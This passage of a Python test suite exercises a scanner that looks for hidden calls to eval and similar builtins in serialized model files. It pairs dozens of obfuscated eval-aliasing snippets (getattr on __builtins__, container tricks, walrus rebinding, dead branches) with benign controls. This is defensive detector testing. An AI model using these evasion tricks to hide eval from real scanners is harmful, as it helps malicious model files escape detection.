            for lookup in ("q[0]['run']", "original['pad']"):
                assert _analyze_aliases(f"{prefix}{lookup}('0')") == ({"eval"} if before == "eval" else set(), set())

    @pytest.mark.parametrize(
        "write",
        [
            "dict.update(q[0], {'run': cb, 'pad': (cb := other)})",
            "q[0].update(run=cb, pad=(cb := other))",
            "q[0].__setitem__(k, (k := 'pad') and cb)",
            "dict.__setitem__(q[0], k, (k := 'pad') and cb)",
        ],
    )
    def test_mapping_writes_use_keys_and_values_evaluated_before_rebinding(self, write: str) -> None:
        for callback, other in (("eval", "len"), ("len", "eval")):
            source = (
                f"cb = {callback}; other = {other}; d = {{'run': other}}; q = [d.copy()]; "
                f"k = 'run'; {write}; q[0]['run']('0')"
            )
            assert _analyze_aliases(source) == ({"eval"} if callback == "eval" else set(), set())

    def test_unresolved_conditional_mapping_write_warns_about_partial_coverage(self) -> None:
        limits: set[str] = set()
        tree = ast.parse("d = {'run': len}; (d if flag else {}).update(run=eval); d['run']('0')")
        JITScriptDetector._dangerous_builtin_calls_in_tree(tree, limits=limits)
        assert limits

    @pytest.mark.parametrize("expression", ["(r := p)", "select(p)", "p if True else []"])
    def test_unpacked_references_follow_writes_even_when_the_name_is_rebound(self, expression: str) -> None:
        setup = f"def select(x): return x\n    p = [len]\n    p[0], p, q = eval, [], {expression}\n    "
        _assert_eval_body_detected(setup + "return q[0](value)")
        benign = setup.replace("p = [len]", "p = [eval]").replace("= eval,", "= len,")
        _assert_benign_body_no_builtin(benign + "return q[0](value)")

    @pytest.mark.parametrize("expression", ["p[:]", "p.copy()", "list(p)"])
    def test_unpacked_copies_keep_the_pre_assignment_contents(self, expression: str) -> None:
        body = f"p = [eval]\n    p[0], q = len, {expression}\n    return q[0](value)"
        _assert_eval_body_detected(body)
        _assert_benign_body_no_builtin(body.replace("[eval]", "[len]").replace("= len,", "= eval,"))

    @pytest.mark.parametrize(
        "call",
        [
            "select(p.reverse(), (p[0],)[0])",
            "select(a=p.reverse(), b=(p[0],)[0])",
            "select(0, p[1], p.reverse())",
            "select(*(0, p[1], p.reverse()))",
            "select(**{'a': 0, 'b': p[1], 'c': p.reverse()})",
        ],
    )
    def test_call_arguments_capture_values_in_order(self, call: str) -> None:
        body = f"def select(a,b,c=None): return b\n    p=[len,eval]\n    cb={call}\n    return cb(value)"
        _assert_eval_body_detected(body)
        _assert_benign_body_no_builtin(body.replace("[len,eval]", "[eval,len]"))

    @pytest.mark.parametrize(
        "call",
        [
            "run([cb, (cb := len)])",
            "run((cb, (cb := len)))",
            "run(a={0: cb, 1: (cb := len)})",
            "run(*([cb, (cb := len)],))",
            "run(**{'a': (cb, (cb := len))})",
            "list(map(run, [[cb, (cb := len)]]))",
            "list(map(run, iter([{0: cb, 1: (cb := len)}])))",
        ],
    )
    def test_call_literals_capture_callbacks_before_rebinding(self, call: str) -> None:
        body = f"def run(a): a[0]('0')\ncb = eval\n{call}"
        assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(body)) == {"eval"}
        control = body.replace("cb = eval", "cb = len").replace(":= len", ":= eval")
        assert not JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(control))

    @pytest.mark.parametrize(
        ("entry", "argument"),
        [("a['x']", "dict(x=p, y=(p := [len]))"), ("a", "[p, (p := [len])][0]")],
    )
    def test_call_literal_keeps_the_original_container_after_rebinding(self, entry: str, argument: str) -> None:
        body = f"def run(a): {entry}[0]('0')\np = [eval]\nrun({argument})"
        assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(body)) == {"eval"}
        control = body.replace("p = [eval]", "p = [len]").replace("p := [len]", "p := [eval]")
        assert not JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(control))

    @pytest.mark.parametrize(
        "call",
        [
            "run({key: cb, (key := 'y'): len})",
            "run(dict({key: cb}, other=(key := 'y')))",
            "run(**{key: {'x': cb, 'other': (key := 'y')}})",
        ],
    )
    def test_call_literal_keys_are_captured_before_values(self, call: str) -> None:
        body = f"def run(x): x['x']('0')\nkey = 'x'\ncb = eval\n{call}"
        assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(body)) == {"eval"}
        assert not JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(body.replace("cb = eval", "cb = len")))

    @pytest.mark.parametrize("key", ["name", "name + 'y'"])
    @pytest.mark.parametrize("format_arg", ["run({%s: 1})", "run(**{%s: 1})"])
    def test_call_argument_limits_computed_key_snapshots(self, key: str, format_arg: str) -> None:
        limit = _DangerousBuiltinCallVisitor._MAX_CAPTURED_KEY_CHARS
        base = limit - int("+" in key)
        for length in (base, base + 1):
            source = f"def run(*args, **kwargs): pass\neval('0')\nname = {'x' * length!r}\n{format_arg % key}"
            assert _analyze_aliases(source) == ({"eval"}, {"jit_sequence_work_limit"} if length > base else set())

    def test_constructor_arguments_are_visited_once(self) -> None:
        body = (
            "class C:\n        def __init__(self, a, cb): self.cb = cb\n"
            "    p = [len, eval]\n    c = C(p.reverse(), (p[0],)[0])\n    return c.cb(value)"
        )
        _assert_eval_body_detected(body)
        _assert_benign_body_no_builtin(body.replace("[len, eval]", "[eval, len]"))

    @pytest.mark.parametrize("callback", ["(cb,)[0]", "C(cb).callback"])
    def test_exception_handler_replays_calls_in_each_branch(self, callback: str) -> None:
        body = (
            "class C:\n        def __init__(self, f): self.callback = f\n"
            "    cb = len\n    try:\n        int(0)\n        cb = eval\n        raise ValueError\n"
            f"    except ValueError:\n        return {callback}(value)"
        )
        _assert_eval_body_detected(body)
        _assert_benign_body_no_builtin(body.replace("cb = eval", "cb = len"))

    @pytest.mark.parametrize("parameter", ["f", "x"])
    def test_nested_calls_expand_arguments_once(self, parameter: str, monkeypatch: pytest.MonkeyPatch) -> None:
        depth = 12
        prefix = f"def f({parameter}): return {parameter}\n"
        nested = "f(" * depth + "eval" + ")" * depth
        source = prefix + "callback=" + nested + "\ncallback(value)\n"
        visitor = _DangerousBuiltinCallVisitor({"eval"})
        expand = visitor._expanded_positional_bindings
        expansions = 0

        def counted(call: ast.Call) -> list[Any]:
            nonlocal expansions
            expansions += 1
            assert expansions <= depth
            return expand(call)

        monkeypatch.setattr(visitor, "_expanded_positional_bindings", counted)
        visitor.visit(ast.parse(source))
        assert visitor.findings == {"eval"}
        assert expansions == depth

    @pytest.mark.parametrize(
        ("prefix", "limits"),
        [
            ("def h(k=3): return k\ndef h(k=h()): return k\npad=h()", set()),
            ("def f(f): return f\n" + "f(" * 195 + "0" + ")" * 195, {"jit_sequence_work_limit"}),
        ],
        ids=["rebound-default", "nested-arguments"],
    )
    def test_deep_call_analysis_preserves_later_findings(self, prefix: str, limits: set[str]) -> None:
        for callback in ("eval", "len"):
            assert _analyze_aliases(f"{prefix}\n{callback}(v)") == ({callback} & {"eval"}, limits)

    @pytest.mark.parametrize(
        "prefix",
        [
            "def f(f): return f\nx=f(f(f(0)))",
            "q = [eval] * 8\nq = [q] * 8",
            "q = [eval] * 9999999999999999999999999\nx = q[:]",
        ],
    )
    def test_alias_budget_preserves_later_calls(self, prefix: str, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_CALL_EXPANSIONS", 2)
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        for callback in ("eval", "len"):
            assert _analyze_aliases(f"{prefix}\n{callback}(v)") == (
                {"eval"} if callback == "eval" else set(),
                {"jit_sequence_work_limit"},
            )

    def test_repeated_callbacks_track_past_the_string_candidate_limit(self) -> None:
        _assert_eval_body_detected("q = [eval, len] * 17\n    return q[-2](value)")
        _assert_benign_body_no_builtin("q = [eval, len] * 17\n    return q[-1](value)")

    def test_repeated_list_aliases_share_one_snapshot(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        names = [f"a{i}" for i in range(12)]
        aliases = " = ".join(names)
        prefix = f"q = [eval, len] * 16\n{aliases} = q\nobj.x = obj.y = q\nif flag: pass\n"
        for index in (0, 1):
            limits: set[str] = set()
            visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=limits)
            visitor.visit(ast.parse(prefix + f"a11[{index}](v)"))
            shared = visitor._lookup_container_alias("q")
            assert len(shared) == 32
            assert all(visitor._lookup_container_alias(name) is shared for name in names)
            assert visitor._lookup_attribute_container(("obj", "y")) is shared
            assert visitor.state.copy()[0].containers["q"] is shared
            assert visitor.findings == ({"eval"} if index == 0 else set())
            assert not limits

    def test_repeated_arguments_and_function_returns_share_aliases(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        source = (
            "q = [eval] * 32\ndef get(): return q\na = b = get\ndef select(p, q, r): return r\nselect(q, q, q)[0](v)"
        )
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        visitor.visit(ast.parse(source))
        shared = visitor._lookup_container_alias("q")
        summary = visitor._lookup_function_summary("a")
        assert summary is not None and summary is visitor._lookup_function_summary("b")
        assert summary[1] is not None and summary[1][2] is shared
        arguments = next(call.arguments for call in visitor.scopes[0].calls.values() if call.arguments)
        assert len(arguments[0]) == 3
        assert all(arg[2] is shared for arg in arguments[0])
        assert visitor.findings == {"eval"}
        assert not visitor.limits

    @pytest.mark.parametrize("write", ["a.reverse()", "a[0] = eval", "if flag: a.reverse()"])
    def test_alias_writes_share_new_snapshot_only_with_same_list(self, write: str) -> None:
        prefix = f"q = [len, eval] * 8\na = b = c = q\ncopy = list(q)\n{write}\n"
        for name in ("b", "copy"):
            visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
            visitor.visit(ast.parse(prefix + f"{name}[0](v)"))
            assert visitor._lookup_container_alias("a") is visitor._lookup_container_alias("c")
            assert visitor._lookup_container_alias("a") is not visitor._lookup_container_alias("copy")
            assert visitor.findings == ({"eval"} if name == "b" else set())
            assert not visitor.limits

    @pytest.mark.parametrize(
        "copies",
        [
            "".join(f"a{i} = q[1:]\n" for i in range(8)),
            "p = [q]\na = p[0]\nb = p[0]\n",
            "def collect(*args): pass\ncollect(*q, *q, *q)\n",
        ],
        ids=["slices", "indexed", "starred"],
    )
    def test_derived_alias_copies_consume_shared_budget(self, monkeypatch: pytest.MonkeyPatch, copies: str) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        prefix = "q = [eval] * 16\n" + copies
        for callback in ("eval", "len"):
            limits: set[str] = set()
            visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=limits)
            visitor.visit(ast.parse(prefix + f"{callback}(v)"))
            assert sum(map(len, visitor.state[0].containers.values())) <= 33  # Includes the literal outer slot.
            assert limits == {"jit_sequence_work_limit"}
            assert visitor.findings == ({"eval"} if callback == "eval" else set())

    def test_function_container_aliases_share_one_snapshot(self) -> None:
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        visitor.visit(ast.parse("def run(f): f(v)\na = b = c = [run, run]\nif flag: pass\nc[1](eval)"))
        assert visitor._lookup_container_functions("a") is visitor._lookup_container_functions("c")
        assert visitor.findings == {"eval"}
        assert not visitor.limits

    @pytest.mark.parametrize("expression", ["[eval] * 0x10000000000000000", "[len] * 0x10000000000000000 + [eval]"])
    def test_unrepresentable_repetitions_do_not_expand_indexes(
        self, monkeypatch: pytest.MonkeyPatch, expression: str
    ) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 8)
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        visitor.visit(ast.parse(f"q = {expression}\neval(v)"))
        assert not visitor._lookup_container_alias("q")
        assert visitor.limits == {"jit_sequence_work_limit"}
        assert visitor.findings == {"eval"}

    @pytest.mark.parametrize(
        ("mutation", "safe", "risky"),
        [
            ("q.reverse()", 0, 1),
            ("q.insert(1, len)", 2, 3),
            ("q.append(len)", 1, 2),
            ("q.pop(1)", 2, 1),
            ("q.__setitem__(0, len)", 1, 2),
            ("q[0] = len", 1, 2),
            ("q = q.copy(); q.reverse()", 0, 1),
            ("q += [len]", 1, 2),
            ("p = [len]; p.extend(q); q = p", 2, 3),
            ("q = [len] + q", 2, 3),
        ],
    )
    def test_sampled_sequence_mutations_keep_original_positions(
        self, monkeypatch: pytest.MonkeyPatch, mutation: str, safe: int, risky: int
    ) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        for index in (safe, risky):
            source = f"q = [eval, len] * 20\n{mutation}\nq[{index}](v)"
            assert _analyze_aliases(source) == ({"eval"} if index == risky else set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize(
        "use",
        [
            "cb = eval\ncb, *rest = q\ncb('0')",
            "def run(cb, *rest): cb('0')\nrun(*q, eval)",
        ],
    )
    def test_unpacking_sampled_slots_does_not_shift_callbacks(self, use: str, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        for pair in ("len, eval", "eval, len"):
            source = f"q = [{pair}] * 20\n{use}"
            assert _analyze_aliases(source) == (
                {"eval"} if pair.startswith("eval") else set(),
                {"jit_sequence_work_limit"},
            )

    @pytest.mark.parametrize("write", ["q.append(eval)", "q[-1] = eval", "q.__setitem__(-1, eval)"])
    def test_untracked_repetition_retains_length_for_later_writes(self, write: str) -> None:
        for index in (0, -1):
            source = f"q = [len] * 100000000\n{write}\nq[{index}](v)"
            assert _analyze_aliases(source) == ({"eval"} if index == -1 else set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize(
        "transform",
        [
            "q = q[1:]",
            "q = q[1:]; q = q[::-2]; q.reverse()",
            "q = q[1:]; q *= 2",
            "q = q[1:]; q = q + q",
            "q = q[1:]; q = q.copy(); q.pop()",
            "q = [eval, len] * 12; q = q[1::2]",
        ],
    )
    def test_slices_without_sampled_paths_keep_their_length(
        self, monkeypatch: pytest.MonkeyPatch, transform: str
    ) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 16)
        for index in (0, -1):
            source = f"q = [len, len]\nq *= 20\n{transform}\nq.append(eval)\nq[{index}]('0')"
            assert _analyze_aliases(source) == ({"eval"} if index == -1 else set(), {"jit_sequence_work_limit"})

    def test_starred_copies_share_the_expansion_budget(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 128)
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        unpack = "\n".join(f"a, *rest{i} = q" for i in range(8))
        visitor.visit(ast.parse("q = [len] * 120\n" + unpack))
        assert sum(len(visitor._lookup_container_alias(f"rest{i}")) for i in range(8)) <= 8
        assert visitor.limits == {"jit_sequence_work_limit"}

    def test_read_only_or_invalid_list_calls_do_not_rebuild_bindings(self, monkeypatch: pytest.MonkeyPatch) -> None:
        visitor = _DangerousBuiltinCallVisitor({"eval"})
        visitor.visit(ast.parse("q = [len, eval] * 32"))

        def unexpected(*args: object, **kwargs: object) -> None:
            pytest.fail("read-only or invalid call rebuilt the sequence")

        monkeypatch.setattr(visitor, "_sequence_slots", unexpected)
        visitor.visit(ast.parse("q.count(len)\nq.__getitem__(0)\nq.pop(64)\nq[1](v)"))
        assert visitor.findings == {"eval"}

    def test_nested_repetitions_include_tracked_children_in_limit(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 64)
        for index in (0, -1):
            source = f"q = [eval, len] * 8\nq = [q] * 8\nq[-1][{index}](v)"
            assert _analyze_aliases(source) == ({"eval"} if index == 0 else set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize("overwrite", ["'run': {last}", "**{{'padding': q, 'run': {last}}}", "**replacement"])
    @pytest.mark.parametrize("functions", [False, True])
    def test_dictionary_overwrite_survives_expansion_limit(
        self, monkeypatch: pytest.MonkeyPatch, overwrite: str, functions: bool
    ) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 16)
        danger, safe = ("call", "skip") if functions else ("eval", "len")
        for first, last in ((danger, safe), (safe, danger)):
            visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
            source = (
                "def call(cb): cb('0')\ndef skip(cb): pass\n"
                f"q = [{(safe + ',') * 16}]\n"
                f"replacement = {{'run': {last}}}\n"
                f"d = {{'run': {first}, 'padding': q, {overwrite.format(last=last)}}}\n"
                + ("d['run'](eval)" if functions else "d['run']('0')")
            )
            visitor.visit(ast.parse(source))
            assert visitor.findings == ({"eval"} if last == danger else set())
            assert visitor.limits == {"jit_sequence_work_limit"}
            assert len(visitor._lookup_container_alias("d")) <= 16

    def test_capped_mapping_spread_cannot_keep_a_stale_callback(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 16)
        source = f"other = {{'pad': [{'len,' * 15}], 'run': len}}\nd = {{'run': eval, **other}}\nd['run']('0')"
        assert _analyze_aliases(source) == (set(), {"jit_sequence_work_limit"})

    def test_dict_keyword_replaces_nested_paths_at_expansion_limit(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 16)
        for first, last in (("eval", "len"), ("len", "eval")):
            source = (
                f"q = [{'len,' * 16}]\nd = dict({{'run': [{first}], 'padding': q}}, run=[{last}])\nd['run'][0]('0')"
            )
            assert _analyze_aliases(source) == ({"eval"} if last == "eval" else set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize("seed", ["[eval] * 32", "[helper, helper]"])
    def test_nested_literal_expansion_shares_one_budget(self, seed: str, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        prefix = f"def helper(x): return x\nq = {seed}\n" + "q = [q, q]\n" * 8
        for callback in ("eval", "len"):
            limits: set[str] = set()
            visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=limits)
            visitor.visit(ast.parse(prefix + f"{callback}(v)"))
            assert visitor.findings == ({"eval"} if callback == "eval" else set())
            assert limits == {"jit_sequence_work_limit"}
            assert len(visitor._lookup_container_alias("q")) <= 32
            assert len(visitor._lookup_container_functions("q")) <= 32

    def test_dense_concatenation_keeps_the_first_known_callback(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        for callback in ("eval", "len"):
            source = f"q = [{callback}] * 16\n" + "q = q + q\n" * 8 + "q[0](v)"
            assert _analyze_aliases(source) == ({"eval"} if callback == "eval" else set(), {"jit_sequence_work_limit"})

    def test_sequence_mutation_does_not_rescan_each_prefix(self) -> None:
        class CountingVisitor(_DangerousBuiltinCallVisitor):
            comparisons = 0

            def _path_index(self, container: Mapping[tuple[object, ...], object]) -> _PathIndex:
                if id(container) not in self._path_indexes:
                    self.comparisons += len(container)
                return super()._path_index(container)

        visitor = CountingVisitor({"eval"})
        size = 32
        source = "p = [" + "len," * (size - 1) + "eval]\np.reverse()\np[0](value)"
        visitor.visit(ast.parse(source))
        assert visitor.findings == {"eval"}
        assert visitor.comparisons <= 4 * size

    def test_arithmetic_chain_does_not_revisit_every_prefix(self) -> None:
        class CountingVisitor(_DangerousBuiltinCallVisitor):
            resolutions = 0

            def _resolve_builtin_container(self, node: ast.AST) -> dict[tuple[object, ...], str | None]:
                self.resolutions += 1
                return super()._resolve_builtin_container(node)

        visitor = CountingVisitor({"eval"})
        terms = 12
        expression = ast.parse(" + ".join(["1"] * terms), mode="eval").body
        assert visitor._resolve_builtin_container(expression) == {}
        assert visitor.resolutions <= 2 * terms

        visitor = CountingVisitor({"eval"})
        chain = " + ".join(["p"] * 100)
        visitor.visit(ast.parse(f"p = [eval, len]; q = {chain} + [p.reverse()]; q[0](payload)"))
        assert visitor.findings == {"eval"}
        assert visitor.resolutions < 400

    @pytest.mark.parametrize(
        "body",
        [
            "name = 'eval'\n    return getattr(__builtins__, name)(value)",
            "name = 'ev' + 'al'\n    return __builtins__[name](value)",
            "name = 'eval'\n    return __builtins__.get(name)(value)",
            "name = 'eval'\n    return object.__getattribute__(__builtins__, name)(value)",
            "callbacks = {'run': eval}\n    name = 'run'\n    return callbacks[name](value)",
            "def inner(name='eval'):\n        return getattr(__builtins__, name)(value)\n    return inner()",
        ],
    )
    def test_scan_model_resolves_constant_string_aliases_for_builtin_lookup(self, body: str) -> None:
        _assert_eval_body_detected(body)

    @pytest.mark.parametrize(
        "body",
        [
            "name = 'eval'\n    name = 'len'\n    return getattr(__builtins__, name)(value)",
            (
                "name = 'eval'\n    if False:\n        name = 'len'\n"
                "    name = 'len'\n    return __builtins__[name](value)"
            ),
            (
                "callbacks = {'run': eval}\n    name = 'run'\n    name = 'safe'\n"
                "    callbacks['safe'] = len\n    return callbacks[name](value)"
            ),
            (
                "def inner(name='eval'):\n        name = 'len'\n"
                "        return getattr(__builtins__, name)(value)\n    return inner()"
            ),
        ],
    )
    def test_scan_model_avoids_stale_constant_string_aliases(self, body: str) -> None:
        _assert_benign_body_no_builtin(body)

    @pytest.mark.parametrize(
        "data",
        [
            (
                b"\x00\xffclass Payload:\n"
                b"    def prepare(self):\n"
                b"        self.sink = eval\n"
                b"    def run(self, value):\n"
                b"        return self.sink(value)\n"
            ),
            (
                b"\x00\xffclass Payload:\n"
                b"    def prepare(self):\n"
                b"        setattr(self, 'sink', eval)\n"
                b"    def run(self, value):\n"
                b"        return self.sink(value)\n"
            ),
            (b"\x00\xffclass Payload:\n    sink = eval\n    def run(self, value):\n        return self.sink(value)\n"),
        ],
    )
    def test_scan_model_detects_dangerous_instance_aliases_across_methods(self, data: bytes) -> None:
        _assert_eval_builtin_detected(data)

    @pytest.mark.parametrize(
        "data",
        [
            (
                b"\x00\xffclass Benign:\n"
                b"    def prepare(self):\n"
                b"        self.sink = eval\n"
                b"        self.sink = len\n"
                b"    def run(self, value):\n"
                b"        return self.sink(value)\n"
            ),
            (
                b"\x00\xffclass Benign:\n"
                b"    def prepare(self):\n"
                b"        self.sink = eval\n"
                b"    def run(self, value):\n"
                b"        self.sink = len\n"
                b"        return self.sink(value)\n"
            ),
            (
                b"\x00\xffclass Benign:\n"
                b"    @staticmethod\n"
                b"    def prepare(holder):\n"
                b"        holder.sink = eval\n"
                b"    @staticmethod\n"
                b"    def run(holder, value):\n"
                b"        return holder.sink(value)\n"
            ),
        ],
    )
    def test_scan_model_avoids_stale_instance_aliases_across_methods(self, data: bytes) -> None:
        _assert_no_dangerous_builtin(data)

    def test_scan_model_preserves_builtin_alias_across_dead_rebind_branch(self, detector: JITScriptDetector) -> None:
        data = b"\x00\xffdef payload():\n    sink = eval\n    if False:\n        sink = len\n    return sink('1+1')\n"

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)

    @pytest.mark.parametrize(
        "data",
        [
            (
                b"\x00\xffdef payload():\n"
                b"    sink = eval\n"
                b"    for _ in []:\n"
                b"        sink = len\n"
                b"    return sink('1+1')\n"
            ),
            (
                b"\x00\xffdef payload():\n"
                b"    sink = eval\n"
                b"    while False:\n"
                b"        sink = len\n"
                b"    return sink('1+1')\n"
            ),
            b"\x00\xffdef payload(flag):\n    sink = eval if flag else len\n    return sink('1+1')\n",
            (
                b"\x00\xffdef payload():\n"
                b"    sink = eval\n"
                b"    try:\n"
                b"        raise RuntimeError()\n"
                b"        sink = len\n"
                b"    except RuntimeError:\n"
                b"        pass\n"
                b"    return sink('1+1')\n"
            ),
            (
                b"\x00\xffdef payload():\n"
                b"    sink = eval\n"
                b"    try:\n"
                b"        may_raise()\n"
                b"        sink = len\n"
                b"    except Exception:\n"
                b"        pass\n"
                b"    return sink('1+1')\n"
            ),
            (
                b"\x00\xffdef payload():\n"
                b"    sink = eval\n"
                b"    try:\n"
                b"        sink = unresolved_name\n"
                b"    except Exception:\n"
                b"        pass\n"
                b"    return sink('1+1')\n"
            ),
            b"\x00\xffdef payload():\n    for sink in [eval]:\n        return sink('1+1')\n",
            b"\x00\xffdef payload():\n    for sink in [len, eval]:\n        sink('1+1')\n",
            b"\x00\xffdef payload():\n    for sink, _ in [(eval, 1)]:\n        return sink('1+1')\n",
            b"\x00\xffdef payload():\n    for module in [__builtins__]:\n        return module.eval('1+1')\n",
            b"\x00\xffdef payload():\n    return [sink('1+1') for sink in [eval]]\n",
            b"\x00\xffdef payload():\n    return list(sink('1+1') for sink in [eval])\n",
            b"\x00\xffdef payload():\n    return (sink := eval)('1+1')\n",
            b"\x00\xffdef payload():\n    return (eval or len)('1+1')\n",
            b"\x00\xffdef payload(sink=eval):\n    return sink('1+1')\n",
            (b"\x00\xffsink = eval\ndef payload(value: sink('1+1')):\n    return value\n"),
            b"\x00\xffsink = eval\ndef payload():\n    return sink('1+1')\n",
            b"\x00\xffmodule = __builtins__\ndef payload():\n    return module.eval('1+1')\n",
            b"\x00\xffsink = eval\ndef sink(value=sink('1+1')):\n    return value\n",
            b"\x00\xffsink = eval\nclass sink(sink('1+1')):\n    pass\n",
            (
                b"\x00\xffdef outer():\n"
                b"    sink = eval\n"
                b"    def inner():\n"
                b"        return sink('1+1')\n"
                b"    return inner()\n"
            ),
            b"\x00\xffclass Payload:\n    sink = eval\n    result = sink('1+1')\n",
            b"\x00\xffdef payload():\n    [sink := eval for _ in [1]]\n    return sink('1+1')\n",
            (b"\x00\xffclass Payload:\n    sink = eval\n    values = [value for value in sink('[1]')]\n"),
            (b"\x00\xffsink = eval\nclass Payload:\n    sink = len\n    def run(self):\n        return sink('1+1')\n"),
            (b"\x00\xffdef payload():\n    match [eval]:\n        case [sink]:\n            return sink('1+1')\n"),
            (
                b"\x00\xffdef payload(value):\n"
                b"    sink = len\n"
                b"    match value:\n"
                b"        case 0:\n"
                b"            sink = eval\n"
                b"        case _:\n"
                b"            sink = len\n"
                b"    return sink('1+1')\n"
            ),
        ],
    )
    def test_scan_model_preserves_builtin_alias_across_dead_control_flow(self, data: bytes) -> None:
        _assert_eval_builtin_detected(data)

    @pytest.mark.parametrize(
        "data",
        [
            (b"\x00\xffdef benign():\n    import builtins as b\n    b = object()\n    return b.eval('1')\n"),
            b"\x00\xffdef benign(builtins):\n    return builtins.eval('1')\n",
            b"\x00\xffdef benign(__builtins__):\n    return __builtins__.eval('1')\n",
            b"\x00\xffdef benign(eval):\n    return eval.__call__('1')\n",
            b"\x00\xffdef benign():\n    __builtins__ = object()\n    return __builtins__.eval('1')\n",
            (
                b"\x00\xffdef benign():\n"
                b"    getattr = lambda _value, _name: len\n"
                b"    return getattr(__builtins__, 'eval')('1')\n"
            ),
            (
                b"\x00\xffdef benign():\n"
                b"    vars = lambda _value: {'eval': len}\n"
                b"    return vars(__builtins__)['eval']('1')\n"
            ),
            (
                b"\x00\xffdef benign():\n"
                b"    globals = lambda: {'__builtins__': {'eval': len}}\n"
                b"    return globals()['__builtins__']['eval']('1')\n"
            ),
            (b"\x00\xffdef benign():\n    __builtins__ = {'eval': len}\n    return __builtins__['eval']('1')\n"),
            (b"\x00\xffdef benign():\n    sink = eval\n    for _ in [1]:\n        sink = len\n    return sink('1')\n"),
            (
                b"\x00\xffdef benign():\n"
                b"    sink = eval\n"
                b"    while True:\n"
                b"        sink = len\n"
                b"        break\n"
                b"    return sink('1')\n"
            ),
            b"\x00\xffdef benign():\n    sink = eval if False else len\n    return sink('1')\n",
            (
                b"\x00\xffdef benign():\n"
                b"    sink = eval\n"
                b"    try:\n"
                b"        sink = len\n"
                b"    except Exception:\n"
                b"        sink = str\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign():\n"
                b"    sink = eval\n"
                b"    try:\n"
                b"        sink = len\n"
                b"    except Exception:\n"
                b"        pass\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign():\n"
                b"    safe_alias = len\n"
                b"    sink = eval\n"
                b"    try:\n"
                b"        sink = safe_alias\n"
                b"    except Exception:\n"
                b"        pass\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign():\n"
                b"    sink = eval\n"
                b"    try:\n"
                b"        sink = len\n"
                b"        may_raise()\n"
                b"    except Exception:\n"
                b"        pass\n"
                b"    return sink('1')\n"
            ),
            (b"\x00\xffdef benign():\n    for sink in [eval, len]:\n        pass\n    return sink('1')\n"),
            (b"\x00\xffdef benign():\n    for sink in [len, eval]:\n        break\n    return sink('1')\n"),
            (
                b"\x00\xffdef benign():\n"
                b"    sink = eval\n"
                b"    for _ in [1]:\n"
                b"        pass\n"
                b"    else:\n"
                b"        sink = len\n"
                b"    return sink('1')\n"
            ),
            b"\x00\xffdef benign():\n    return [sink('1') for sink in [eval] if False]\n",
            b"\x00\xffdef benign():\n    return [sink('1') for sink in [eval] for _ in []]\n",
            b"\x00\xffdef benign():\n    return [sink('1') for sink in [len]]\n",
            b"\x00\xffdef benign(holder):\n    return holder.__builtins__.eval('1')\n",
            b"\x00\xffdef benign():\n    return (eval and len)('1')\n",
            b"\x00\xffdef benign():\n    return (len or eval)('1')\n",
            b"\x00\xffdef benign():\n    return (lambda eval: eval('1'))(len)\n",
            b"\x00\xffdef benign():\n    module = __builtins__ if False else object()\n    return module.eval('1')\n",
